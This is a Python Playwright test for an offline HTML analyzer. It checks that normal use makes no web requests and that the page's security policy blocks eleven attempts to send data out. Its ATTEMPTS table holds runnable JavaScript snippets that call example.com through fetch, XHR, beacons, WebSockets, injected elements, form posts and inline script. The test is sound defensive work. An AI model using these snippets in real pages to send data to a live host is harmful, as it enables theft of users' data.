"""Try to send data out of the page and check that the browser stops it.

pip install playwright && playwright install chromium
python tests/test_egress.py          Set CHROME to use an installed browser.
Every attempt goes to example.com with no real data.
"""
import os
import pathlib
import sys
from playwright.sync_api import sync_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
PAGE = (ROOT / "ConditionalAccessAnalyzer.html").as_uri()


def element(tag, prop, extra=""):
    return f"(() => {{ const n = document.createElement('{tag}'); {extra} n.{prop} = 'https://example.com/'; document.body.append(n); }})()"


ATTEMPTS = {
    "fetch": "fetch('https://example.com/').catch(() => {})",
    "XMLHttpRequest": "(() => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.com/'); x.send(); })()",
    "sendBeacon": "navigator.sendBeacon('https://example.com/', 'x')",
    "WebSocket": "(() => { try { new WebSocket('wss://example.com/'); } catch {} })()",
    "EventSource": "(() => { try { new EventSource('https://example.com/'); } catch {} })()",
    "image": element("img", "src"),
    "script file": element("script", "src"),
    "stylesheet": element("link", "href", "n.rel = 'stylesheet';"),
    "frame": element("iframe", "src"),
    "form post": "(() => { const f = document.createElement('form'); f.method = 'POST'; f.action = 'https://example.com/'; document.body.append(f); f.submit(); })()",
    "injected inline script": "(() => { const s = document.createElement('script'); s.textContent = 'window.ran = true'; document.body.append(s); })()",
}
failed = False
with sync_playwright() as p:
    browser = p.chromium.launch(executable_path=os.environ.get("CHROME"))

    # Normal use: load, analyze, open every section and save both reports.
    page, seen = browser.new_page(accept_downloads=True), []
    page.on("request", lambda r: seen.append(r.url))
    page.goto(PAGE)
    page.set_input_files("#first-file", ROOT / "tests" / "sample-export.json")
    for name in ("Findings", "Policies", "Microsoft-managed", "Overview"):
        page.locator("nav button", has_text=name).click()
    for name in ("Save CSV", "Save PowerPoint"):
        with page.expect_download():
            page.get_by_role("button", name=name).click()
    outside = [u for u in seen if not u.startswith(("file:", "blob:"))]
    failed |= bool(outside)
    print(f"{'ok' if not outside else 'FAILED':12} normal use makes no web request {outside or ''}")

    for name, code in ATTEMPTS.items():
        page = browser.new_page()
        page.route("**://example.com/**", lambda route: route.abort())
        page.goto(PAGE)
        page.evaluate("() => { window.found = []; document.addEventListener('securitypolicyviolation', e => window.found.push(e.effectiveDirective)); }")
        page.evaluate(f"() => {{ {code}; }}")
        page.wait_for_timeout(400)
        found = sorted(set(page.evaluate("() => window.found")))
        failed |= not found
        print(f"{'BLOCKED' if found else 'NOT BLOCKED':12} {name:24} {', '.join(found)}")
        page.close()
    browser.close()
sys.exit(failed)
